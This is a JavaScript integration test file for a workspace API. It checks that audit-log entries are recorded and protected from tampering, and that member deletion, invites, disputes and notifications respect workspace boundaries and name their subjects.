    it('force-deleting a member who appears in the log -> 409, member untouched, NO member.removed entry', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const chidi = await seedPerson(workspace.id, { name: 'Chidi History' });
      await insertRows(workspace.id, [{ actor_member_id: chidi.member.id, action: 'member.accepted' }]);
      const before = (await getLog(workspace.id, adminAuth)).body.meta.pagination.total;

      const res = await request(app).delete(`${base(workspace.id)}/members/${chidi.member.id}?force=true`).set('Authorization', adminAuth);

      expect(res.status).toBe(409);
      expect(res.body.error.message).toMatch(/cannot be permanently deleted/i);
      expect(JSON.stringify(res.body)).not.toMatch(/foreign key|audit_log_actor/i);
      const { data: row } = await supabaseAdmin.from('workspace_members').select('deleted_at, is_active').eq('id', chidi.member.id).single();
      expect(row).toEqual({ deleted_at: null, is_active: true });
      expect(await entriesFor(workspace.id, adminAuth, 'member.removed')).toHaveLength(0);
      expect((await getLog(workspace.id, adminAuth)).body.meta.pagination.total).toBe(before);
    });

    it('after that refusal, a normal (soft) removal works and is recorded once', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const chidi = await seedPerson(workspace.id, { name: 'Chidi History' });
      await insertRows(workspace.id, [{ actor_member_id: chidi.member.id }]);
      await request(app).delete(`${base(workspace.id)}/members/${chidi.member.id}?force=true`).set('Authorization', adminAuth);

      const res = await request(app).delete(`${base(workspace.id)}/members/${chidi.member.id}`).set('Authorization', adminAuth);

      expect(res.status).toBe(200);
      expect((await supabaseAdmin.from('workspace_members').select('deleted_at').eq('id', chidi.member.id).single()).data.deleted_at).not.toBeNull();
      expect(await entriesFor(workspace.id, adminAuth, 'member.removed')).toHaveLength(1);
    });

    it('force-deleting a member with no history really deletes them, and the entry says so', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const fresh = await seedPerson(workspace.id, { name: 'Never Acted' });

      const res = await request(app).delete(`${base(workspace.id)}/members/${fresh.member.id}?force=true`).set('Authorization', adminAuth);

      expect(res.status).toBe(200);
      expect((await supabaseAdmin.from('workspace_members').select('id').eq('id', fresh.member.id)).data).toEqual([]);
      const [entry] = await entriesFor(workspace.id, adminAuth, 'member.removed');
      expect(detailsOf(entry)).toEqual({ Member: 'Never Acted', 'Permanently deleted': 'Yes' });
    });

    it('a force delete cannot reach a member of another workspace', async () => {
      const a = await seedTenant();
      const b = await seedTenant();
      const victim = await seedPerson(b.workspace.id);

      const res = await request(app).delete(`${base(a.workspace.id)}/members/${victim.member.id}?force=true`).set('Authorization', a.adminAuth);

      expect(res.status).toBe(404);
      expect((await supabaseAdmin.from('workspace_members').select('id').eq('id', victim.member.id)).data).toHaveLength(1);
    });
  });

  // ───────────────────────────────────────────── additional finding (AF-1)
  describe('AF-1: joining through an invite is recorded in the workspace', () => {
    it('member.accepted has the workspace and the new member as actor, so it shows on Activities', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const created = await request(app).post(`${base(workspace.id)}/invites`).set('Authorization', adminAuth).send({});
      expect(created.status).toBeLessThan(300);
      const token = created.body.data.invite?.token ?? created.body.data.token;

      const userId = crypto.randomUUID();
      const email = `joiner-${userId}@example.test`;
      const { error } = await supabaseAdmin.from('users').insert({ id: userId, email, full_name: 'Joining Jide' });
      expect(error).toBeNull();
      const { authHeader } = mockAuthenticatedRequest({ supabaseAdmin, userId, email });
      const accepted = await request(app).post(`/v1/invites/${token}/accept`).set('Authorization', authHeader);
      expect(accepted.status).toBe(200);

      const [entry] = await entriesFor(workspace.id, adminAuth, 'member.accepted');
      expect(entry).toBeDefined();
      expect(entry.actor_name).toBe('Joining Jide');
      expect(detailsOf(entry)).toEqual({ Member: 'Joining Jide' });

      const { data: rows } = await supabaseAdmin.from('audit_log').select('workspace_id, actor_user_id, actor_member_id').eq('action', 'member.accepted').eq('actor_user_id', userId);
      expect(rows).toEqual([{ workspace_id: workspace.id, actor_user_id: userId, actor_member_id: accepted.body.data.member.id }]);
    });
  });

  // ───────────────────────────────────────────────────────────── cross-feature
  describe('cross-feature: the audit-log trigger still protects history', () => {
    it('audit rows remain append-only (UPDATE and DELETE are refused by the database)', async () => {
      const { workspace } = await seedTenant();
      await insertRows(workspace.id, [{ metadata: { keep: true } }]);
      const { data: [row] } = await supabaseAdmin.from('audit_log').select('id').eq('workspace_id', workspace.id);

      const upd = await supabaseAdmin.from('audit_log').update({ action: 'tampered' }).eq('id', row.id);
      const del = await supabaseAdmin.from('audit_log').delete().eq('id', row.id);

      expect(upd.error).toBeTruthy();
      expect(del.error).toBeTruthy();
    });
  });

  // ───────────────────────────────────────────── merge-readiness review
  describe('review: audit snapshots stay inside the workspace and name their subject', () => {
    it('removing a member from another workspace\'s group -> 404, nothing removed, no names logged', async () => {
      const a = await seedTenant();
      const b = await seedTenant();
      const outsider = await seedPerson(b.workspace.id, { name: 'Other Tenant Person' });
      const created = await request(app).post(`${base(b.workspace.id)}/groups`).set('Authorization', b.adminAuth)
        .send({ name: 'Other Tenant Group', member_ids: [outsider.member.id] });
      const groupId = created.body.data.group.id;

      const res = await request(app).delete(`${base(a.workspace.id)}/groups/${groupId}/members/${outsider.member.id}`).set('Authorization', a.adminAuth);

      expect(res.status).toBe(404);
      const { data: stillThere } = await supabaseAdmin.from('group_members').select('workspace_member_id').eq('group_id', groupId);
      expect(stillThere).toEqual([{ workspace_member_id: outsider.member.id }]);
      expect(await entriesFor(a.workspace.id, a.adminAuth, 'group.member_removed')).toEqual([]);
    });

    it('a resolved dispute names the pool, whose payment it was and the amount', async () => {
      const { workspace, admin, adminAuth } = await seedTenant();
      const payer = await seedPerson(workspace.id, { name: 'Disputed Dayo' });
      const { container } = await seedContainerWithParticipants(supabaseAdmin, {
        workspaceId: workspace.id, createdBy: admin.id, containerOverrides: { name: 'Dues' },
      });
      const { data: entry, error } = await supabaseAdmin.from('ledger_entries').insert(buildLedgerEntry({
        workspace_id: workspace.id, container_id: container.id, contributor_id: payer.member.id,
        recorded_by: admin.id, status: 'confirmed', confirmed_by: admin.id, confirmed_at: new Date().toISOString(),
      })).select().single();
      expect(error).toBeNull();
      const raised = await request(app).post(`${base(workspace.id)}/containers/${container.id}/ledger/${entry.id}/dispute`)
        .set('Authorization', adminAuth).send({ reason: 'The amount looks wrong' });
      expect(raised.status).toBe(201);
      const resolved = await request(app).post(`${base(workspace.id)}/disputes/${raised.body.data.dispute.id}/resolve`)
        .set('Authorization', adminAuth).send({ resolution_note: 'Checked the receipt', outcome: 'payment_valid' });
      expect(resolved.status).toBe(200);

      const [logged] = await entriesFor(workspace.id, adminAuth, 'dispute.resolved');
      expect(detailsOf(logged)).toEqual({
        Container: 'Dues',
        Contributor: 'Disputed Dayo',
        Amount: `${entry.original_amount} ${entry.original_currency}`,
        Outcome: 'Payment confirmed valid',
      });
    });
  });

  // ───────────────────────────────────────────── timeline + notification follow-ups
  describe('activities entries and notifications name what they are about', () => {
    it('an edited milestone says which milestone', async () => {
      const { workspace, adminAuth } = await seedTenant();
      const created = await request(app).post(`${base(workspace.id)}/milestones`).set('Authorization', adminAuth)
        .send({ title: 'Ada graduates', milestone_date: '2026-06-01' });
      expect(created.status).toBe(201);
      const edited = await request(app).patch(`${base(workspace.id)}/milestones/${created.body.data.milestone.id}`)
        .set('Authorization', adminAuth).send({ description: 'With honours' });
      expect(edited.status).toBe(200);

      const [logged] = await entriesFor(workspace.id, adminAuth, 'milestone.updated');
      expect(detailsOf(logged)).toEqual({ Title: 'Ada graduates', Changed: 'description' });
    });

    it('a raised dispute notifies admins with the pool name, not its id', async () => {
      const { workspace, admin, adminAuth } = await seedTenant();
      const { container } = await seedContainerWithParticipants(supabaseAdmin, {
        workspaceId: workspace.id, createdBy: admin.id, containerOverrides: { name: 'Burial Levy' },
      });
      const { data: entry, error } = await supabaseAdmin.from('ledger_entries').insert(buildLedgerEntry({
        workspace_id: workspace.id, container_id: container.id, contributor_id: admin.id,
        recorded_by: admin.id, status: 'confirmed', confirmed_by: admin.id, confirmed_at: new Date().toISOString(),
      })).select().single();
      expect(error).toBeNull();
      const raised = await request(app).post(`${base(workspace.id)}/containers/${container.id}/ledger/${entry.id}/dispute`)
        .set('Authorization', adminAuth).send({ reason: 'The amount looks wrong' });
      expect(raised.status).toBe(201);

      const { data: rows } = await supabaseAdmin.from('notifications').select('body')
        .eq('workspace_id', workspace.id).eq('type', 'contribution_disputed');
      expect(rows.length).toBeGreaterThan(0);
      expect(rows[0].body).toContain('in Burial Levy');
      expect(rows[0].body).not.toContain(container.id);
    });
  });
});

